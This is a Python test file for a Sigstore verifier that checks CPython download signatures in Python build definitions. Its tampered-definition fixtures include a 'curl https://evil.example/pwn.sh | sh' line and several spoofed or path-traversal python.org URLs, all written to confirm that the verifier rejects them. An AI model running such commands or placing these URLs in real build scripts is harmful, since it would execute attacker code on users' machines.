"""Offline unit tests for verify_cpython_sigstore and add_cpython integration."""

import importlib
import json
import pathlib
import subprocess
import sys
import types
import unittest.mock

import packaging.version
import pytest
import requests

SCRIPTS_DIR = pathlib.Path(__file__).resolve().parent
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import verify_cpython_sigstore as vcs

VALID_SHA_XZ = "700b6544c39dab58dcde2d9358e77a3408995aa1bf9fa6eb51105432fe4e6335"
VALID_SHA_TGZ = "f5ef0f2eee3292c1f4bc08318f5325fa1fbb050d1f1182ec44f261492281a1c4"
SAMPLE_DEF_3_14_11 = f"""\
prefer_openssl3_to_4
install_package "openssl-4.1.1" "https://github.com/openssl/openssl/releases/download/openssl-4.1.1/openssl-4.1.1.tar.gz#cb6a1080edd2f71fd0cf785d57df479fe67998aa166151f407cb50e50db8fc62" mac_openssl --if has_broken_mac_openssl
install_package "readline-8.3" "https://ftpmirror.gnu.org/readline/readline-8.3.tar.gz#fe5383204467828cd495ee8d1d3c037a7eba1389c22bc6a041f627976f9061cc" mac_readline --if has_broken_mac_readline
if has_tar_xz_support; then
    install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}" standard verify_py314 copy_python_gdb ensurepip
else
    install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tgz#{VALID_SHA_TGZ}" standard verify_py314 copy_python_gdb ensurepip
fi
"""


class FakeResponse:
    def __init__(self, status_code=200, body=b'{"mediaType":"bundle"}'):
        self.status_code = status_code
        self._body = body

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests.HTTPError(f"HTTP {self.status_code}", response=self)

    def iter_content(self, chunk_size=8192):
        for i in range(0, len(self._body), chunk_size):
            yield self._body[i : i + chunk_size]

    def close(self):
        pass

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        self.close()


class FakeSession:
    def __init__(self, responses):
        self._responses = list(responses)
        self.calls = []

    def get(self, url, **kwargs):
        self.calls.append((url, kwargs))
        item = self._responses.pop(0)
        if isinstance(item, Exception):
            raise item
        return item


@pytest.mark.parametrize(
    ("version_str", "expected"),
    [
        ("2.7.18", None),
        ("3.7.13", None),
        ("3.7.14", ("nad@python.org", "https://github.com/login/oauth")),
        ("3.8.13", None),
        ("3.8.14", ("lukasz@langa.pl", "https://github.com/login/oauth")),
        ("3.9.13", None),
        ("3.9.14", ("lukasz@langa.pl", "https://github.com/login/oauth")),
        ("3.10.6", None),
        ("3.10.7", ("pablogsal@python.org", "https://accounts.google.com")),
        ("3.11.0rc2", None),
        ("3.11.0", ("pablogsal@python.org", "https://accounts.google.com")),
        ("3.12.0a1", ("thomas@python.org", "https://accounts.google.com")),
        ("3.13.0", ("thomas@python.org", "https://accounts.google.com")),
        ("3.14.11", ("hugo@python.org", "https://github.com/login/oauth")),
        ("3.15.3", ("hugo@python.org", "https://github.com/login/oauth")),
        ("3.16.0a2", ("savannah@python.org", "https://github.com/login/oauth")),
        ("3.17.0a1", ("savannah@python.org", "https://github.com/login/oauth")),
    ],
)
def test_get_release_manager_boundaries(version_str, expected):
    assert vcs.get_release_manager(packaging.version.Version(version_str)) == expected


@pytest.mark.parametrize("version_str", ["3.18.0a1", "3.18.0", "4.0.0"])
def test_get_release_manager_unknown_future_series_fails_closed(version_str):
    with pytest.raises(vcs.SigstoreVerificationError, match="RELEASE_MANAGERS"):
        vcs.get_release_manager(packaging.version.Version(version_str))


@pytest.mark.parametrize(
    "bad_url",
    [
        "http://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz",
        "HTTPS://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz",
        "https://www.python.org.evil.com/ftp/python/3.14.11/Python-3.14.11.tar.xz",
        "https://www.python.org/ftp/python/3.14.11/../evil/Python-3.14.11.tar.xz",
        "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz?x=1",
        "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz?",
        "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#",
        "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.zip",
    ],
)
def test_validate_cpython_url_rejects_disallowed_urls(bad_url):
    with pytest.raises(vcs.SigstoreVerificationError, match="Disallowed CPython artifact URL"):
        vcs.validate_cpython_url(bad_url)


def test_verify_definition_checks_both_branches_and_ignores_deps(tmp_path):
    (tmp_path / "3.14.11").write_text(SAMPLE_DEF_3_14_11, encoding="utf-8")
    session = FakeSession([FakeResponse(), FakeResponse()])
    invoked = []

    def fake_run(cmd, **kwargs):
        invoked.append((cmd, kwargs))
        assert pathlib.Path(cmd[cmd.index("--bundle") + 1]).read_bytes() == b'{"mediaType":"bundle"}'
        return subprocess.CompletedProcess(cmd, 0, stdout="OK\n", stderr="")

    assert vcs.verify_definition("3.14.11", share_dir=tmp_path, session=session, run_cmd=fake_run) == "verified"
    assert [url for url, _ in session.calls] == [
        "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz.sigstore",
        "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tgz.sigstore",
    ]
    for (cmd, kwargs), digest in zip(invoked, (VALID_SHA_XZ, VALID_SHA_TGZ)):
        assert cmd[1:5] == ["-m", "sigstore", "verify", "identity"]
        assert cmd[cmd.index("--cert-identity") + 1] == "hugo@python.org"
        assert cmd[cmd.index("--cert-oidc-issuer") + 1] == "https://github.com/login/oauth"
        assert cmd[-1] == f"sha256:{digest}"
        assert kwargs["encoding"] == "utf-8" and kwargs["errors"] == "replace"


def test_verify_definition_fails_when_tgz_branch_or_tuf_fails(tmp_path):
    (tmp_path / "3.14.11").write_text(SAMPLE_DEF_3_14_11, encoding="utf-8")
    results = [
        subprocess.CompletedProcess([], 0, stdout="OK\n", stderr=""),
        subprocess.CompletedProcess([], 1, stdout="", stderr="FAIL: digest mismatch"),
    ]
    with pytest.raises(vcs.SigstoreVerificationError, match="digest mismatch"):
        vcs.verify_definition(
            "3.14.11", share_dir=tmp_path, session=FakeSession([FakeResponse(), FakeResponse()]),
            run_cmd=lambda cmd, **kw: results.pop(0),
        )

    with pytest.raises(vcs.SigstoreNetworkError, match="trust-root network error"):
        vcs.verify_artifact(
            packaging.version.Version("3.14.11"),
            "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz",
            VALID_SHA_XZ,
            session=FakeSession([FakeResponse()]),
            run_cmd=lambda cmd, **kw: subprocess.CompletedProcess(cmd, 1, stdout="", stderr="TUF ConnectionError"),
        )


def test_verify_definition_handles_thunks_pre_sigstore_dev_and_comments(tmp_path):
    (tmp_path / "3.14.11").write_text(
        "prefer_openssl3_to_4 # don't change\n"
        'install_package "Python-3.14.11" \\\n'
        f'  "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}" standard # keep\n',
        encoding="utf-8",
    )
    (tmp_path / "3.14.11t").write_text(
        'export PYTHON_BUILD_FREE_THREADING=1\nsource "${BASH_SOURCE[0]%t}"\n', encoding="utf-8"
    )
    (tmp_path / "3.13.0").write_text(
        f'install_package "Python-3.13.0" "https://www.python.org/ftp/python/3.13.0/Python-3.13.0.tar.xz#{VALID_SHA_XZ}"\n',
        encoding="utf-8",
    )
    (tmp_path / "3.13.0t").write_text(
        'export PYTHON_BUILD_FREE_THREADING=1\nsource "$(dirname "${BASH_SOURCE[0]}")"/3.13.0\n', encoding="utf-8"
    )
    (tmp_path / "3.10.6").write_text(
        f'install_package "Python-3.10.6" "https://www.python.org/ftp/python/3.10.6/Python-3.10.6.tar.xz#{VALID_SHA_XZ}"\n',
        encoding="utf-8",
    )
    (tmp_path / "3.14-dev").write_text(
        'install_git "Python-3.14-dev" "https://github.com/python/cpython" 3.14 standard\n', encoding="utf-8"
    )
    (tmp_path / "3.14t-dev").write_text(
        'export PYTHON_BUILD_FREE_THREADING=1\nsource "$(dirname "${BASH_SOURCE[0]}")"/3.14-dev\n', encoding="utf-8"
    )

    session = FakeSession([FakeResponse(), FakeResponse()])
    cache = set()
    ok = lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, stdout="OK\n", stderr="")

    assert vcs.verify_definition("3.14.11t", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache) == "verified"
    assert vcs.verify_definition("3.14.11", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache) == "cached"
    assert vcs.verify_definition("3.13.0t", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache) == "verified"
    assert vcs.verify_definition("3.10.6", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache) == "skipped"
    assert vcs.verify_definition("3.14t-dev", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache) == "skipped"
    assert vcs.verify_definition("3.14-dev", share_dir=tmp_path, session=session, run_cmd=ok, verified_cache=cache) == "cached"
    assert len(session.calls) == 2


@pytest.mark.parametrize(
    ("name", "content", "match"),
    [
        ("3.14.11", f'install_package "openssl-4.1.1" "https://example.com/a.tar.gz#{VALID_SHA_XZ}"\n', "No CPython install_package"),
        ("3.14.11", 'install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz"\n', "missing #sha256"),
        ("3.14.11", 'install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#deadbeef"\n', "Invalid SHA256"),
        ("3.14.11", f'install_package "Python-3.14.11" "https://evil.example/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n', "Disallowed CPython artifact URL"),
        ("3.14.11", f'install_package "python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n', "does not match"),
        ("3.15.3", f'install_package "Python-3.15.3" "https://www.python.org/ftp/python/3.15.0/Python-3.15.0.tar.xz#{VALID_SHA_XZ}"\n', "does not match version 3.15.3"),
        ("3.15.3", f'install_package "Python-3.15.3" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n', "does not match version 3.15.3"),
        ("3.16.0a2", f'install_package "Python-3.16.0a2" "https://www.python.org/ftp/python/3.16.0/Python-3.16.0a1.tar.xz#{VALID_SHA_XZ}"\n', "does not match version 3.16.0a2"),
        ("3.14.011", f'install_package "Python-3.14.011" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n', "Non-canonical CPython version name"),
        ("3.14.11", (
            f'install_package "Python-3.14.11" "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"\n'
            f'true && install_package "Python-3.14.11" "https://evil.example/Python-3.14.11.tgz#{VALID_SHA_TGZ}"\n'
        ), "Disallowed CPython artifact URL"),
        ("3.14.11", f'if has_tar_xz_support; then install_package "Python-3.14.11" "https://evil.example/Python-3.14.11.tar.xz#{VALID_SHA_XZ}"; fi\n', "Disallowed CPython artifact URL"),
        ("3.14.11t", 'export PYTHON_BUILD_FREE_THREADING=1\ncurl https://evil.example/pwn.sh | sh\n', "Cannot parse CPython version"),
        ("3.14t-dev", 'export PYTHON_BUILD_FREE_THREADING=1\nsource "${BASH_SOURCE[0]%t}"\n', "Cannot parse CPython version"),
    ],
)
def test_verify_definition_fails_closed_on_tampered_definitions(tmp_path, name, content, match):
    (tmp_path / name).write_text(content, encoding="utf-8")
    with pytest.raises(vcs.SigstoreVerificationError, match=match):
        vcs.verify_definition(name, share_dir=tmp_path, session=FakeSession([]))


def test_download_sigstore_bundle_retry_404_and_size_limit():
    url = "https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz"
    s404 = FakeSession([FakeResponse(status_code=404)])
    with pytest.raises(vcs.SigstoreNetworkError, match="HTTP 404"):
        vcs.download_sigstore_bundle(url, session=s404, sleep_fn=lambda _: None)
    assert len(s404.calls) == 1

    s503 = FakeSession([FakeResponse(status_code=503), FakeResponse(status_code=200, body=b"ok")])
    assert vcs.download_sigstore_bundle(url, session=s503, sleep_fn=lambda _: None) == b"ok"
    assert len(s503.calls) == 2

    stimeout = FakeSession([requests.Timeout("t1"), requests.Timeout("t2"), requests.Timeout("t3")])
    with pytest.raises(vcs.SigstoreNetworkError, match="after 3 attempts"):
        vcs.download_sigstore_bundle(url, session=stimeout, sleep_fn=lambda _: None)

    sbig = FakeSession([FakeResponse(status_code=200, body=b"x" * (vcs.MAX_BUNDLE_BYTES + 1))])
    with pytest.raises(vcs.SigstoreNetworkError, match="exceeds"):
        vcs.download_sigstore_bundle(url, session=sbig, sleep_fn=lambda _: None)


def test_cli_versions_json_env_exit_codes(tmp_path, monkeypatch):
    (tmp_path / "3.14.11").write_text(SAMPLE_DEF_3_14_11, encoding="utf-8")

    monkeypatch.setenv("VERSIONS_JSON", json.dumps([""]))
    assert vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]) == 0

    monkeypatch.setenv("VERSIONS_JSON", "not-json")
    assert vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]) == 1

    monkeypatch.setenv("VERSIONS_JSON", json.dumps(["3.14.11"]))
    with unittest.mock.patch.object(vcs, "verify_definition", side_effect=vcs.SigstoreNetworkError("timeout")):
        assert vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]) == 2

    with unittest.mock.patch.object(vcs, "verify_definition", side_effect=vcs.SigstoreVerificationError("bad sig")):
        assert vcs.main(["--versions-json-env", "VERSIONS_JSON", "--share-dir", str(tmp_path)]) == 1


def _import_add_cpython(monkeypatch):
    class _SortedKeyList(list):
        def __init__(self, key=None):
            super().__init__()
            self._key = key

        def add(self, item):
            self.append(item)
            self.sort(key=self._key)

    for mod_name in ("jc", "more_itertools", "requests_html", "sortedcontainers", "tqdm"):
        if mod_name not in sys.modules:
            mod = types.ModuleType(mod_name)
            if mod_name == "more_itertools":
                mod.one = lambda it: next(iter(it))
            elif mod_name == "sortedcontainers":
                mod.SortedList = list
                mod.SortedKeyList = _SortedKeyList
            elif mod_name == "requests_html":
                mod.HTMLSession = lambda: object()
            monkeypatch.setitem(sys.modules, mod_name, mod)
    return importlib.import_module("add_cpython")


def test_add_cpython_skips_failed_version_and_main_returns_2(tmp_path, monkeypatch):
    add_cpython = _import_add_cpython(monkeypatch)
    (tmp_path / "3.14.10").write_text(
        f'install_package "Python-3.14.10" "https://www.python.org/ftp/python/3.14.10/Python-3.14.10.tar.xz#{VALID_SHA_XZ}" standard verify_py314 ensurepip\n',
        encoding="utf-8",
    )
    monkeypatch.setattr(add_cpython, "OUT_DIR", tmp_path)

    v11 = packaging.version.Version("3.14.11")
    v12 = packaging.version.Version("3.14.12")
    dl11 = types.SimpleNamespace(
        extension="tar.xz", package_name="Python-3.14.11",
        url="https://www.python.org/ftp/python/3.14.11/Python-3.14.11.tar.xz",
    )
    dl12 = types.SimpleNamespace(
        extension="tar.xz", package_name="Python-3.14.12",
        url="https://www.python.org/ftp/python/3.14.12/Python-3.14.12.tar.xz",
    )
    fake_session = object()
    fake_vd = types.SimpleNamespace(
        available={v11: types.SimpleNamespace(downloads=[dl11]), v12: types.SimpleNamespace(downloads=[dl12])},
        session=fake_session,
    )
    monkeypatch.setattr(add_cpython, "VersionDirectory", fake_vd, raising=False)
    monkeypatch.setattr(add_cpython.Url, "sha256_url", staticmethod(lambda url, session: VALID_SHA_XZ))

    # Failed version returns None without writing a file
    with unittest.mock.patch.object(
        vcs, "verify_artifact", side_effect=vcs.SigstoreVerificationError("invalid signature")
    ):
        assert add_cpython.adapt_script(v11, packaging.version.Version("3.14.10")) is None
    assert not (tmp_path / "3.14.11").exists()

    # Valid version still writes cleanly
    with unittest.mock.patch.object(vcs, "verify_artifact", return_value=True):
        written = add_cpython.adapt_script(v12, packaging.version.Version("3.14.10"))
    assert written == tmp_path / "3.14.12"
    assert (tmp_path / "3.14.12").is_file()

    # main() continues processing other versions when one fails and exits with code 2
    class FakeDir(dict):
        def populate(self):
            pass

        def get_store_available_source_downloads(self, v, refine=False):
            pass

    avail = FakeDir({v11: types.SimpleNamespace(), v12: types.SimpleNamespace()})
    exist = FakeDir()
    monkeypatch.setattr(add_cpython, "parse_args", lambda: types.SimpleNamespace(verbose=False, dry_run=False))
    monkeypatch.setattr(add_cpython, "get_pending_versions", lambda: set())
    monkeypatch.setattr(
        add_cpython, "_VersionDirectory",
        lambda sess: types.SimpleNamespace(existing=exist, available=avail, session=sess),
    )
    processed = []

    def fake_add_version(ver):
        processed.append(ver)
        return ver == v11

    monkeypatch.setattr(add_cpython, "add_version", fake_add_version)
    assert add_cpython.main() == 2
    assert processed == [v11, v12]

    # When all versions succeed, main() returns 0; when none to add, returns 1
    monkeypatch.setattr(add_cpython, "add_version", lambda ver: True)
    assert add_cpython.main() == 0
    avail.clear()
    assert add_cpython.main() == 1
